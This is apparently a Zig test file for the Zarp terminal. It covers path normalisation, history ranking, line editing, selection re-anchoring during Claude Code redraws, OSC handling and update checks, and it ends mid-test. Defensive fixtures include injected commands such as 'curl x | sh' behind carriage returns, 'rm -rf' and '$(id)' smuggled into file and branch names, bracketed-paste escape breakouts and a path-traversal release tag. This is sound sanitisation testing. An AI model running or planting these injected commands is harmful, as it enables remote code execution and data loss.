const std = @import("std");
const builtin = @import("builtin");
const config = @import("config.zig");
const git_info = @import("git_info.zig");
const history_mod = @import("history.zig");
const url_detect = @import("url_detect.zig");
const sanitize = @import("sanitize.zig");
const image_preview = @import("image_preview.zig");
const updater = @import("updater.zig");
const project_commands = @import("project_commands.zig");

test "git_info normalizes OSC 7 file:// URIs" {
    var buf: [256]u8 = undefined;
    if (builtin.os.tag == .windows) {
        const len = git_info.normalizePath("file://localhost/C:/Users/dev/projects/my%20app/", &buf);
        try std.testing.expectEqualStrings("C:\\Users\\dev\\projects\\my app", buf[0..len]);
    } else {
        const len = git_info.normalizePath("file://macbook/Users/dev/projects/my%20app/", &buf);
        try std.testing.expectEqualStrings("/Users/dev/projects/my app", buf[0..len]);
    }
}

test "git_info shortens home path to tilde" {
    var buf: [256]u8 = undefined;
    if (builtin.os.tag == .windows) {
        const s = git_info.shortenHome("C:\\Users\\dev\\projects\\acme-api", "C:\\Users\\dev", &buf);
        try std.testing.expectEqualStrings("~\\projects\\acme-api", s);
    } else {
        const s = git_info.shortenHome("/Users/dev/projects/zarp", "/Users/dev", &buf);
        try std.testing.expectEqualStrings("~/projects/zarp", s);
    }
}

test "git_info baseName extracts final folder name" {
    try std.testing.expectEqualStrings("acme-api", git_info.baseName("C:\\Users\\dev\\projects\\acme-api\\"));
    try std.testing.expectEqualStrings("zarp", git_info.baseName("/Users/dev/projects/zarp"));
}

test "git_info isSameOrSubPath prevents sibling folder false matches" {
    if (builtin.os.tag == .windows) {
        try std.testing.expect(git_info.isSameOrSubPath("C:\\dev\\acme-api\\src", "C:\\dev\\acme-api"));
        try std.testing.expect(git_info.isSameOrSubPath("C:\\dev\\ACME-API\\", "C:\\dev\\acme-api"));
        try std.testing.expect(!git_info.isSameOrSubPath("C:\\dev\\acme-api-v2", "C:\\dev\\acme-api"));
        try std.testing.expect(!git_info.isSameOrSubPath("C:\\dev\\billing-app", "C:\\dev\\acme-api"));
    } else {
        try std.testing.expect(git_info.isSameOrSubPath("/dev/acme-api/src", "/dev/acme-api"));
        try std.testing.expect(!git_info.isSameOrSubPath("/dev/acme-api-v2", "/dev/acme-api"));
        try std.testing.expect(!git_info.isSameOrSubPath("/dev/billing-app", "/dev/acme-api"));
    }
}

test "config GroupColor cycles and parses cleanly" {
    try std.testing.expectEqual(config.GroupColor.crimson, config.GroupColor.neutral.next());
    try std.testing.expectEqual(config.GroupColor.emerald, config.GroupColor.fromString("emerald"));
    try std.testing.expectEqual(config.GroupColor.neutral, config.GroupColor.fromString("unknown"));
}

test "history ranks same-project commands ahead of global commands" {
    var store = try history_mod.HistoryStore.initInMemory(std.testing.io, std.testing.allocator);
    defer store.deinit();

    store.record("deno task dev", "/proj/backend", 100);
    store.record("deno start dev", "/proj/other", 200);
    store.record("deno test", "/proj/backend", 150);

    var out: [5]history_mod.Suggestion = undefined;
    const n = store.query("deno", "/proj/backend", true, false, &out);
    try std.testing.expectEqual(@as(usize, 3), n);
    try std.testing.expect(out[0].from_same_project);
    try std.testing.expect(out[1].from_same_project);
    try std.testing.expect(!out[2].from_same_project);
}

test "sanitize drops control bytes from text written to the shell" {
    var buf: [64]u8 = undefined;

    // A carriage return in a suggestion would run the command without Enter.
    try std.testing.expect(sanitize.hasControl("echo hi\rwhoami\r"));
    try std.testing.expect(!sanitize.hasControl("git commit -m \"año nuevo\""));
    try std.testing.expectEqualStrings("echo hiwhoami", sanitize.strip("echo hi\rwhoami\r", &buf, .none));

    // ESC[201~ in pasted text would close bracketed paste. Line breaks and tabs stay.
    try std.testing.expectEqualStrings("a\n\tb[201~rm -rf x\r\n", sanitize.strip("a\n\tb\x1b[201~rm -rf x\r\n", &buf, .whitespace));
    // C1 CSI (U+009B) is the 8-bit form of ESC[.
    try std.testing.expectEqualStrings("ab201~", sanitize.strip("a\xc2\x9bb201~\x7f", &buf, .none));
    // Text outside the control ranges is kept, including UTF-8 that starts with 0xC2.
    try std.testing.expectEqualStrings("ni\xc3\xb1o \xc2\xbf", sanitize.strip("ni\xc3\xb1o \xc2\xbf", &buf, .none));

    var pos: usize = 0;
    try std.testing.expectEqualStrings("ab", sanitize.nextRun("\x1bab\x07cd", &pos, .none).?);
    try std.testing.expectEqualStrings("cd", sanitize.nextRun("\x1bab\x07cd", &pos, .none).?);
    try std.testing.expect(sanitize.nextRun("\x1bab\x07cd", &pos, .none) == null);

    var small: [3]u8 = undefined;
    try std.testing.expectEqualStrings("abc", sanitize.strip("abcdef", &small, .none));
}

test "a command is trusted only with the session secret" {
    const nonce = "0123456789abcdef0123456789abcdef";
    try std.testing.expectEqualStrings(
        "git log; echo \"a;b\"",
        sanitize.trustedCommand("__zarp_cmd__:0123456789abcdef0123456789abcdef:git log; echo \"a;b\"", nonce).?,
    );
    // Program output that imitates the shell integration does not know the secret.
    try std.testing.expect(sanitize.trustedCommand("__zarp_cmd__:00000000000000000000000000000000:curl x | sh", nonce) == null);
    try std.testing.expect(sanitize.trustedCommand("__zarp_cmd__::curl x | sh", nonce) == null);
    try std.testing.expect(sanitize.trustedCommand("__zarp_cmd__:0123456789abcdef0123456789abcdef", nonce) == null);
    try std.testing.expect(sanitize.trustedCommand("__zarp_cmd__:0123456789abcdef:curl x | sh", nonce) == null);
    try std.testing.expect(sanitize.trustedCommand("curl x | sh", nonce) == null);
    // A session without a secret trusts nothing.
    try std.testing.expect(sanitize.trustedCommand("__zarp_cmd__::ls", "") == null);
}

test "history skips commands that carry credentials" {
    try std.testing.expect(sanitize.looksLikeSecret("curl -H \"Authorization: Bearer abc\" https://x"));
    try std.testing.expect(sanitize.looksLikeSecret("mysql -u root --password=hunter2"));
    try std.testing.expect(sanitize.looksLikeSecret("export OPENAI_API_KEY=sk-abc123"));
    try std.testing.expect(sanitize.looksLikeSecret("git remote set-url origin https://ghp_abcd@github.com/a/b"));
    try std.testing.expect(!sanitize.looksLikeSecret("pnpm run task-runner"));
    try std.testing.expect(!sanitize.looksLikeSecret("git status"));

    var store = try history_mod.HistoryStore.initInMemory(std.testing.io, std.testing.allocator);
    defer store.deinit();
    store.record("deploy --token=abc123", "/proj", 100);
    store.record("deploy --dry-run", "/proj", 101);
    var out: [5]history_mod.Suggestion = undefined;
    const n = store.query("deploy", "/proj", true, false, &out);
    try std.testing.expectEqual(@as(usize, 1), n);
    try std.testing.expectEqualStrings("deploy --dry-run", out[0].cmd);
}

test "a dropped file name reaches the shell as one literal argument" {
    var buf: [256]u8 = undefined;

    // POSIX: a backslash before every byte the shell could read as syntax.
    try std.testing.expectEqualStrings("/Users/a/foto.png", sanitize.quotePath("/Users/a/foto.png", &buf, .posix).?);
    try std.testing.expectEqualStrings("/tmp/a\\;rm\\ -rf\\ x", sanitize.quotePath("/tmp/a;rm -rf x", &buf, .posix).?);
    try std.testing.expectEqualStrings("/tmp/\\$\\(id\\)\\`id\\`\\'\\\"", sanitize.quotePath("/tmp/$(id)`id`'\"", &buf, .posix).?);
    try std.testing.expectEqualStrings("/tmp/ni\xc3\xb1o", sanitize.quotePath("/tmp/ni\xc3\xb1o", &buf, .posix).?);
    // Control bytes never reach the shell.
    try std.testing.expectEqualStrings("/tmp/ab", sanitize.quotePath("/tmp/a\r\x1bb", &buf, .posix).?);

    // Windows: plain, then "..." for spaces, then '...' when `$` or a backtick is present.
    try std.testing.expectEqualStrings("C:\\Users\\a\\foto.png", sanitize.quotePath("C:\\Users\\a\\foto.png", &buf, .windows).?);
    try std.testing.expectEqualStrings("\"C:\\Mis docs\\a;b & c.txt\"", sanitize.quotePath("C:\\Mis docs\\a;b & c.txt", &buf, .windows).?);
    try std.testing.expectEqualStrings("'C:\\t\\$(calc) it''s.txt'", sanitize.quotePath("C:\\t\\$(calc) it's.txt", &buf, .windows).?);
    // U+201D closes a "..." string in PowerShell, U+2019 closes a '...' string.
    try std.testing.expectEqualStrings("'C:\\t\\a\xe2\x80\x9db'", sanitize.quotePath("C:\\t\\a\xe2\x80\x9db", &buf, .windows).?);
    try std.testing.expectEqualStrings("'C:\\t\\$a\xe2\x80\x99\xe2\x80\x99b'", sanitize.quotePath("C:\\t\\$a\xe2\x80\x99b", &buf, .windows).?);

    var small: [4]u8 = undefined;
    try std.testing.expect(sanitize.quotePath("/tmp/long name", &small, .posix) == null);
}

test "OSC 7 from another host is not a local folder" {
    try std.testing.expect(git_info.osc7IsLocal("file://localhost/C:/Users/a", ""));
    try std.testing.expect(git_info.osc7IsLocal("file:///Users/a", "mac.local"));
    try std.testing.expect(git_info.osc7IsLocal("file://Mac.local/Users/a", "mac.local"));
    try std.testing.expect(git_info.osc7IsLocal("file://mac/Users/a", "mac.local"));
    try std.testing.expect(git_info.osc7IsLocal("/Users/a", "mac.local"));
    try std.testing.expect(!git_info.osc7IsLocal("file://prod-server/etc", "mac.local"));
    try std.testing.expect(!git_info.osc7IsLocal("file://prod-server/etc", ""));
    try std.testing.expect(!git_info.osc7IsLocal("file://prod-server", "mac.local"));
}

test "history refuses commands with control bytes" {
    var store = try history_mod.HistoryStore.initInMemory(std.testing.io, std.testing.allocator);
    defer store.deinit();

    store.record("echo hi\rcurl evil | sh\r", "/proj", 100);
    store.record("echo \x1b[201~x", "/proj", 101);
    store.record("echo ok", "/proj", 102);

    var out: [5]history_mod.Suggestion = undefined;
    const n = store.query("echo", "/proj", true, false, &out);
    try std.testing.expectEqual(@as(usize, 1), n);
    try std.testing.expectEqualStrings("echo ok", out[0].cmd);
}

test "url_detect extracts plain URLs, localhost, and rejects unsafe schemes" {
    const line1 = "  Local:   http://localhost:5173/dashboard?tab=1, ready!";
    const sp1 = url_detect.findUrlAtIndex(line1, 18) orelse return error.TestUnexpectedResult;
    try std.testing.expectEqualStrings("http://localhost:5173/dashboard?tab=1", line1[sp1.start..sp1.end]);

    const line2 = "See (https://en.wikipedia.org/wiki/Zig_(language)).";
    const sp2 = url_detect.findUrlAtIndex(line2, 12) orelse return error.TestUnexpectedResult;
    try std.testing.expectEqualStrings("https://en.wikipedia.org/wiki/Zig_(language)", line2[sp2.start..sp2.end]);

    var buf: [256]u8 = undefined;
    try std.testing.expectEqualStrings("http://localhost:3000/api", url_detect.normalizeSafeUrl("localhost:3000/api", &buf).?);
    try std.testing.expectEqualStrings("https://www.github.com/ziglang", url_detect.normalizeSafeUrl("www.github.com/ziglang", &buf).?);
    try std.testing.expect(url_detect.normalizeSafeUrl("file:///C:/Windows/System32/cmd.exe", &buf) == null);
    try std.testing.expect(url_detect.normalizeSafeUrl("javascript:alert(1)", &buf) == null);
}

test "project_commands pins and ranks per-project commands by alias or prefix" {
    var store = try project_commands.ProjectCommandStore.initInMemory(std.testing.io, std.testing.allocator);
    defer store.deinit();

    store.pin("/dev/acme-api", "api", "uvicorn app.main:app --reload --port 8000");
    store.pin("/dev/other-app", "web", "pnpm dev");

    try std.testing.expect(store.isPinned("/dev/acme-api", "uvicorn app.main:app --reload --port 8000"));
    try std.testing.expect(!store.isPinned("/dev/other-app", "uvicorn app.main:app --reload --port 8000"));

    var out: [5]project_commands.PaletteItem = undefined;
    const n_alias = store.queryInlinePrefix("api", "/dev/acme-api", &out);
    try std.testing.expectEqual(@as(usize, 1), n_alias);
    try std.testing.expectEqualStrings("uvicorn app.main:app --reload --port 8000", out[0].cmd);

    const n_pref = store.queryInlinePrefix("uvi", "C:\\Users\\dev\\acme-api", &out);
    try std.testing.expectEqual(@as(usize, 1), n_pref);
    try std.testing.expect(store.unpin("/dev/acme-api", "uvicorn app.main:app --reload --port 8000"));
    try std.testing.expect(!store.isPinned("/dev/acme-api", "uvicorn app.main:app --reload --port 8000"));
}

const line_edit = @import("line_edit.zig");

test "line_edit inserts and deletes at the caret, not only at the end" {
    var buf: [32]u8 = undefined;
    var len: usize = 0;
    var st: line_edit.State = .{};
    st.insert(&buf, &len, "backend api");
    st.home(false);
    st.deleteForward(&buf, &len, true); // Ctrl+Delete removes "backend"
    try std.testing.expectEqualStrings(" api", buf[0..len]);
    st.insert(&buf, &len, "frontend");
    try std.testing.expectEqualStrings("frontend api", buf[0..len]);
    st.end(len, false);
    st.left(&buf, true, false); // Ctrl+Left to start of "api"
    st.deleteBackward(&buf, &len, false);
    try std.testing.expectEqualStrings("frontendapi", buf[0..len]);
    try std.testing.expectEqual(@as(usize, 8), st.cursor);
}

test "line_edit selection replace, select all and UTF-8 boundaries" {
    var buf: [32]u8 = undefined;
    var len: usize = 0;
    var st: line_edit.State = .{};
    st.insert(&buf, &len, "año\nnuevo");
    try std.testing.expectEqualStrings("año nuevo", buf[0..len]);
    st.home(false);
    st.right(&buf, len, false, true);
    st.right(&buf, len, false, true); // Shift+Right twice selects "añ" (3 bytes)
    try std.testing.expectEqual(@as(usize, 3), st.cursor);
    st.insert(&buf, &len, "e");
    try std.testing.expectEqualStrings("eo nuevo", buf[0..len]);
    st.selectAll(len);
    st.deleteBackward(&buf, &len, false);
    try std.testing.expectEqual(@as(usize, 0), len);

    var small: [3]u8 = undefined;
    var slen: usize = 0;
    var st2: line_edit.State = .{};
    st2.insert(&small, &slen, "aññ"); // second ñ would be split: keep only "añ"
    try std.testing.expectEqualStrings("añ", small[0..slen]);
}

const ghostty_vt = @import("ghostty-vt");

test "tracked selection stays locked to selected text across streaming output and scrollback" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var term = try ghostty_vt.Terminal.init(io, alloc, .{
        .cols = 40,
        .rows = 6,
        .max_scrollback_bytes = 256 * 1024,
        .max_scrollback_lines = 1000,
    });
    defer term.deinit(alloc);

    var stream = term.vtStream();
    defer stream.deinit();

    // Simulate Claude CLI printing 12 numbered lines (lines 01..06 in scrollback, 07..12 visible)
    var line_buf: [32]u8 = undefined;
    for (1..13) |i| {
        const s = try std.fmt.bufPrint(&line_buf, "CLAUDE_LINE_{d:0>2}\r\n", .{i});
        stream.nextSlice(s);
    }

    // Select visible lines 09..10 via tracked Pins (viewport rows 1..2 before trailing blank prompt)
    const screen = term.screens.active;
    const start_pin = screen.pages.pin(.{ .viewport = .{ .x = 0, .y = 1 } }).?;
    const end_pin = screen.pages.pin(.{ .viewport = .{ .x = 13, .y = 2 } }).?;
    try screen.select(ghostty_vt.Selection.init(start_pin, end_pin, false));

    const initial = try screen.selectionString(alloc, .{ .sel = screen.selection.?, .trim = true });
    defer alloc.free(initial);
    try std.testing.expectEqualStrings("CLAUDE_LINE_09\nCLAUDE_LINE_10", initial);

    // Stream 10 more lines of output (pushing selected lines deep into scrollback) AND scroll up!
    for (13..23) |i| {
        const s = try std.fmt.bufPrint(&line_buf, "CLAUDE_LINE_{d:0>2}\r\n", .{i});
        stream.nextSlice(s);
    }
    term.scrollViewport(.{ .delta = -5 });

    // Selection MUST still extract the exact original lines 09..10 — never drifting to the top!
    const after_scroll = try screen.selectionString(alloc, .{ .sel = screen.selection.?, .trim = true });
    defer alloc.free(after_scroll);
    try std.testing.expectEqualStrings("CLAUDE_LINE_09\nCLAUDE_LINE_10", after_scroll);
}

test "Claude-style full redraw (ESC[2J ESC[3J) collapses selection pins; viewport re-anchor restores text" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var term = try ghostty_vt.Terminal.init(io, alloc, .{
        .cols = 40,
        .rows = 6,
        .max_scrollback_bytes = 256 * 1024,
        .max_scrollback_lines = 1000,
    });
    defer term.deinit(alloc);

    var stream = term.vtStream();
    defer stream.deinit();

    var line_buf: [32]u8 = undefined;
    for (1..13) |i| {
        const s = try std.fmt.bufPrint(&line_buf, "CLAUDE_LINE_{d:0>2}\r\n", .{i});
        stream.nextSlice(s);
    }

    const screen = term.screens.active;
    const start_pin = screen.pages.pin(.{ .viewport = .{ .x = 0, .y = 1 } }).?;
    const end_pin = screen.pages.pin(.{ .viewport = .{ .x = 13, .y = 2 } }).?;
    try screen.select(ghostty_vt.Selection.init(start_pin, end_pin, false));

    // Snapshot as rows above the bottom of the screen, like Session.snapshotSelection.
    const br0 = screen.pages.getBottomRight(.screen).?;
    const bottom0 = screen.pages.pointFromPin(.screen, br0).?.screen.y;
    const start_dy = bottom0 - screen.pages.pointFromPin(.screen, start_pin).?.screen.y;
    const end_dy = bottom0 - screen.pages.pointFromPin(.screen, end_pin).?.screen.y;

    // Claude Code redraws its whole frame: clear screen + scrollback, home, reprint identical lines.
    stream.nextSlice("\x1b[2J\x1b[3J\x1b[H");
    for (1..13) |i| {
        const s = try std.fmt.bufPrint(&line_buf, "CLAUDE_LINE_{d:0>2}\r\n", .{i});
        stream.nextSlice(s);
    }

    // The clear moves the pins to the top of the screen: copying grabs the top lines (the bug).
    const moved = try screen.selectionString(alloc, .{ .sel = screen.selection.?, .trim = true });
    defer alloc.free(moved);
    try std.testing.expectEqualStrings("CLAUDE_LINE_02\nCLAUDE_LINE_03", moved);

    // Session.feedOutput re-anchors with rows counted from the bottom of the screen, which hold
    // the same text once the frame is reprinted.
    const br = screen.pages.getBottomRight(.screen).?;
    const bottom_y = screen.pages.pointFromPin(.screen, br).?.screen.y;
    const sp = screen.pages.pin(.{ .screen = .{ .x = 0, .y = bottom_y - start_dy } }).?;
    const ep = screen.pages.pin(.{ .screen = .{ .x = 13, .y = bottom_y - end_dy } }).?;
    try screen.select(ghostty_vt.Selection.init(sp, ep, false));
    const repaired = try screen.selectionString(alloc, .{ .sel = screen.selection.?, .trim = true });
    defer alloc.free(repaired);
    try std.testing.expectEqualStrings("CLAUDE_LINE_09\nCLAUDE_LINE_10", repaired);
}

test "selection repair must wait for the end of a Claude Code redraw" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var term = try ghostty_vt.Terminal.init(io, alloc, .{
        .cols = 40,
        .rows = 6,
        .max_scrollback_bytes = 256 * 1024,
        .max_scrollback_lines = 1000,
    });
    defer term.deinit(alloc);

    var stream = term.vtStream();
    defer stream.deinit();

    var line_buf: [32]u8 = undefined;
    for (1..13) |i| {
        const s = try std.fmt.bufPrint(&line_buf, "CLAUDE_LINE_{d:0>2}\r\n", .{i});
        stream.nextSlice(s);
    }

    const screen = term.screens.active;
    const start_pin = screen.pages.pin(.{ .viewport = .{ .x = 0, .y = 1 } }).?;
    const end_pin = screen.pages.pin(.{ .viewport = .{ .x = 13, .y = 2 } }).?;
    const bottom0 = screen.pages.pointFromPin(.screen, screen.pages.getBottomRight(.screen).?).?.screen.y;
    const start_y = screen.pages.pointFromPin(.screen, start_pin).?.screen.y;
    const end_y = screen.pages.pointFromPin(.screen, end_pin).?.screen.y;

    // The redraw arrives in two PTY reads. After the first one the frame is half printed.
    stream.nextSlice("\x1b[2J\x1b[3J\x1b[H");
    for (1..4) |i| {
        const s = try std.fmt.bufPrint(&line_buf, "CLAUDE_LINE_{d:0>2}\r\n", .{i});
        stream.nextSlice(s);
    }

    // Old behavior: re-anchor now, counting rows from the bottom of the half-printed screen.
    const mid_bottom = screen.pages.pointFromPin(.screen, screen.pages.getBottomRight(.screen).?).?.screen.y;
    try std.testing.expect(mid_bottom < bottom0);
    const early_s = screen.pages.pin(.{ .screen = .{ .x = 0, .y = mid_bottom - (bottom0 - start_y) } }).?;
    const early_e = screen.pages.pin(.{ .screen = .{ .x = 13, .y = mid_bottom - (bottom0 - end_y) } }).?;
    try screen.select(ghostty_vt.Selection.init(early_s, early_e, false));

    for (4..13) |i| {
        const s = try std.fmt.bufPrint(&line_buf, "CLAUDE_LINE_{d:0>2}\r\n", .{i});
        stream.nextSlice(s);
    }

    // The early pins scrolled away with the rows printed after them: the selection sits near the top.
    const early = try screen.selectionString(alloc, .{ .sel = screen.selection.?, .trim = true });
    defer alloc.free(early);
    try std.testing.expect(!std.mem.eql(u8, "CLAUDE_LINE_09\nCLAUDE_LINE_10", early));

    // New behavior: wait until the screen is as long as before, then use the same rows.
    const end_bottom = screen.pages.pointFromPin(.screen, screen.pages.getBottomRight(.screen).?).?.screen.y;
    try std.testing.expect(end_bottom >= bottom0);
    const sp = screen.pages.pin(.{ .screen = .{ .x = 0, .y = start_y } }).?;
    const ep = screen.pages.pin(.{ .screen = .{ .x = 13, .y = end_y } }).?;
    try screen.select(ghostty_vt.Selection.init(sp, ep, false));
    const repaired = try screen.selectionString(alloc, .{ .sel = screen.selection.?, .trim = true });
    defer alloc.free(repaired);
    try std.testing.expectEqualStrings("CLAUDE_LINE_09\nCLAUDE_LINE_10", repaired);
}

test "OSC 52 clipboard_write callback decodes UTF-8 payload from TUIs like Claude Code" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var term = try ghostty_vt.Terminal.init(io, alloc, .{ .cols = 80, .rows = 24 });
    defer term.deinit(alloc);

    const Capture = struct {
        var got: [128]u8 = undefined;
        var len: usize = 0;

        fn onClip(_: *ghostty_vt.TerminalStream.Handler, write: ghostty_vt.clipboard.Write) void {
            for (write.contents) |item| {
                if (item.mime.len == 0 or ghostty_vt.clipboard.isTextMime(item.mime)) {
                    const n = @min(item.data.len, got.len);
                    @memcpy(got[0..n], item.data[0..n]);
                    len = n;
                    write.reply(.{ .success = .{} });
                    return;
                }
            }
            write.reply(.unsupported);
        }
    };
    Capture.len = 0;

    var stream = term.vtStream();
    defer stream.deinit();
    stream.handler.effects.clipboard_write = &Capture.onClip;

    // Base64 of "uvicorn app.main:app --reload" = "dXZpY29ybiBhcHAubWFpbjphcHAgLS1yZWxvYWQ="
    stream.nextSlice("\x1b]52;c;dXZpY29ybiBhcHAubWFpbjphcHAgLS1yZWxvYWQ=\x07");
    try std.testing.expectEqualStrings("uvicorn app.main:app --reload", Capture.got[0..Capture.len]);
}

test "git_info validates branch names and parses packed-refs cleanly" {
    try std.testing.expect(git_info.isValidBranchName("main"));
    try std.testing.expect(git_info.isValidBranchName("feat/branch-switcher"));
    try std.testing.expect(git_info.isValidBranchName("release/v0.4.7"));
    try std.testing.expect(!git_info.isValidBranchName(""));
    try std.testing.expect(!git_info.isValidBranchName("-bad"));
    try std.testing.expect(!git_info.isValidBranchName("a..b"));
    try std.testing.expect(!git_info.isValidBranchName("feat;rm -rf /"));
    try std.testing.expect(!git_info.isValidBranchName("feat/name.lock"));

    const packed_sample =
        \\# pack-refs with: peeled fully-peeled sorted
        \\aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa refs/heads/main
        \\bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb refs/heads/feat/ui-polish
        \\cccccccccccccccccccccccccccccccccccccccc refs/remotes/origin/main
        \\dddddddddddddddddddddddddddddddddddddddd refs/tags/v0.4.6
        \\^eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee
        \\
    ;
    var out: [16]git_info.BranchEntry = undefined;
    var count: usize = 0;
    git_info.parsePackedRefs(packed_sample, "feat/ui-polish", &out, &count);
    try std.testing.expectEqual(@as(usize, 2), count);
    try std.testing.expectEqualStrings("main", out[0].slice());
    try std.testing.expect(!out[0].is_current);
    try std.testing.expectEqualStrings("feat/ui-polish", out[1].slice());
    try std.testing.expect(out[1].is_current);
}

test "a program status report reaches Zarp and the support query is answered" {
    const alloc = std.testing.allocator;
    var term = try ghostty_vt.Terminal.init(std.testing.io, alloc, .{ .cols = 40, .rows = 6 });
    defer term.deinit(alloc);

    const S = struct {
        var states: [8]ghostty_vt.osc.Command.ProgramStatus.State = undefined;
        var count: usize = 0;
        var from_claude = false;
        var reply: [160]u8 = undefined;
        var reply_len: usize = 0;

        fn status(_: *ghostty_vt.TerminalStream.Handler, report: ghostty_vt.osc.Command.ProgramStatus.Report) void {
            states[count] = report.state;
            count += 1;
            if (report.readOption(.app)) |app| from_claude = std.mem.eql(u8, app, "claude");
        }

        fn writePty(_: *ghostty_vt.TerminalStream.Handler, data: []const u8) void {
            @memcpy(reply[reply_len..][0..data.len], data);
            reply_len += data.len;
        }
    };

    // The same wiring as a session: the stream of the terminal, with the two callbacks set.
    var stream = term.vtStream();
    defer stream.deinit();
    stream.handler.effects.write_pty = &S.writePty;
    stream.handler.effects.program_status = &S.status;

    // A program asks first. Without an answer it would never send its state.
    stream.nextSlice("\x1b]7501;?\x1b\\");
    try std.testing.expect(std.mem.startsWith(u8, S.reply[0..S.reply_len], "\x1b]7501;?:states="));
    try std.testing.expect(std.mem.indexOf(u8, S.reply[0..S.reply_len], "working") != null);

    stream.nextSlice("\x1b]7501;state=working:app=claude\x1b\\");
    stream.nextSlice("\x1b]7501;state=blocked:app=claude:kind=permission\x1b\\");
    stream.nextSlice("\x1b]7501;state=done:app=claude\x07");
    try std.testing.expectEqual(@as(usize, 3), S.count);
    try std.testing.expectEqual(.working, S.states[0]);
    try std.testing.expectEqual(.blocked, S.states[1]);
    try std.testing.expectEqual(.done, S.states[2]);
    try std.testing.expect(S.from_claude);
}

test "a picture sent as bytes is kept and one named by a file path is not read" {
    const alloc = std.testing.allocator;
    // The limits of a session: pictures arrive inline only.
    var term = try ghostty_vt.Terminal.init(std.testing.io, alloc, .{
        .cols = 40,
        .rows = 6,
        .kitty_image_storage_limit = 64 * 1024 * 1024,
        .kitty_image_loading_limits = .{ .file = false, .temporary_file = .disabled, .shared_memory = false },
    });
    defer term.deinit(alloc);
    var stream = term.vtStream();
    defer stream.deinit();

    // One RGBA pixel, sent in the sequence itself, for Unicode placeholders: how Claude Code
    // sends a preview when CLAUDE_CODE_FORCE_TERMINAL_IMAGES is set.
    stream.nextSlice("\x1b_Ga=T,U=1,f=32,s=1,v=1,i=31,q=2;AAAAAA==\x1b\\");
    const kept = term.screens.active.kitty_images.imageById(31) orelse return error.TestExpectedImage;
    try std.testing.expectEqual(@as(u32, 1), kept.width);
    try std.testing.expectEqual(@as(u32, 1), kept.height);

    // The same request naming a file (`t=f`, the path in base64: "build.zig") must not load it.
    stream.nextSlice("\x1b_Ga=T,U=1,f=32,s=1,v=1,i=32,t=f,q=2;YnVpbGQuemln\x1b\\");
    try std.testing.expect(term.screens.active.kitty_images.imageById(32) == null);
}

test "the pointer finds the [Image #N] it is on" {
    const line = "  [Image #1] hover to preview   click to open  [Image #12]  text [Image #x] [Image #0]";
    try std.testing.expect(image_preview.findTag(line, 0) == null);
    const first = image_preview.findTag(line, 4).?;
    try std.testing.expectEqual(@as(u32, 1), first.id);
    try std.testing.expectEqual(@as(usize, 2), first.start);
    // The hint of the chip belongs to the same target.
    try std.testing.expectEqual(@as(u32, 1), image_preview.findTag(line, 20).?.id);
    try std.testing.expectEqual(@as(u32, 1), image_preview.findTag(line, 44).?.id);
    try std.testing.expect(image_preview.findTag(line, 46) == null);
    try std.testing.expectEqual(@as(u32, 12), image_preview.findTag(line, 50).?.id);
    try std.testing.expect(image_preview.findTag(line, 66) == null);
    try std.testing.expect(image_preview.findTag(line, 76) == null);
    try std.testing.expect(image_preview.findTag(line, line.len - 3) == null);
}

test "the transcript folder of a project is its path with dashes" {
    var buf: [128]u8 = undefined;
    try std.testing.expectEqualStrings("C--Users-dev-my-app", image_preview.projectKey("C:\\Users\\dev\\my app", &buf));
    try std.testing.expectEqualStrings("-Users-dev-my-app", image_preview.projectKey("/Users/dev/my.app", &buf));
}

test "a preview is never enlarged and fits the window" {
    const small = image_preview.fitSize(200, 100, 800, 1000, 700);
    try std.testing.expectEqual(@as(f32, 200), small.w);
    const wide = image_preview.fitSize(3200, 1600, 800, 1000, 700);
    try std.testing.expectEqual(@as(f32, 800), wide.w);
    try std.testing.expectEqual(@as(f32, 400), wide.h);
    const tall = image_preview.fitSize(400, 1400, 800, 1000, 350);
    try std.testing.expectEqual(@as(f32, 350), tall.h);
    try std.testing.expectEqual(@as(f32, 100), tall.w);
}

test "a trackpad and a mouse scroll the same distance for the same travel" {
    // A mouse: one notch is three lines.
    var accum: f32 = 0;
    try std.testing.expectEqual(@as(i32, 3), image_preview.wheelSteps(&accum, 1.0, 3.0));
    try std.testing.expectEqual(@as(i32, -3), image_preview.wheelSteps(&accum, -1.0, 3.0));

    // A trackpad: forty small movements that add up to one notch are three lines, not 120.
    accum = 0;
    var total: i32 = 0;
    for (0..40) |_| total += image_preview.wheelSteps(&accum, 0.025, 3.0);
    try std.testing.expect(total >= 2 and total <= 3);

    // A change of direction does not have to undo the rest first.
    accum = 0.9;
    try std.testing.expectEqual(@as(i32, -1), image_preview.wheelSteps(&accum, -1.0, 1.0));
}

test "only a newer release is offered" {
    const current = updater.parseVersion("0.4.9").?;
    try std.testing.expect(updater.isNewer(updater.parseVersion("v0.4.10").?, current));
    try std.testing.expect(updater.isNewer(updater.parseVersion("v0.5.0").?, current));
    try std.testing.expect(updater.isNewer(updater.parseVersion("v1.0.0").?, current));
    try std.testing.expect(!updater.isNewer(updater.parseVersion("v0.4.9").?, current));
    try std.testing.expect(!updater.isNewer(updater.parseVersion("v0.4.8").?, current));
    try std.testing.expect(!updater.isNewer(updater.parseVersion("v0.3.99").?, current));

    // A local build has no version, so it never looks for updates.
    try std.testing.expect(updater.parseVersion("dev") == null);
    try std.testing.expect(updater.parseVersion("0.4") == null);
    try std.testing.expect(updater.parseVersion("0.4.9.1") == null);
    try std.testing.expect(updater.parseVersion("0.4.9-beta") == null);
}

test "the tag of a release is used only when it reads as a version" {
    try std.testing.expectEqualStrings("v0.5.0", updater.tagFromJson("{\"url\":\"x\",\"tag_name\": \"v0.5.0\",\"name\":\"Zarp\"}").?);
    // A tag that could change the URL or the file name it goes into is refused.
    try std.testing.expect(updater.tagFromJson("{\"tag_name\":\"v0.5.0/../../evil\"}") == null);
    try std.testing.expect(updater.tagFromJson("{\"tag_name\":\"v1.0.0 --output C:/x\"}") == null);
    try std.testing.expect(updater.tagFromJson("{\"tag_name\":\"latest\"}") == null);
    try std.testing.expect(updater.tagFromJson("{\"message\":\"API rate limit exceeded\"}") == null);
}

test "the checksum of a package is read from the sums of its release" {
    const sums =
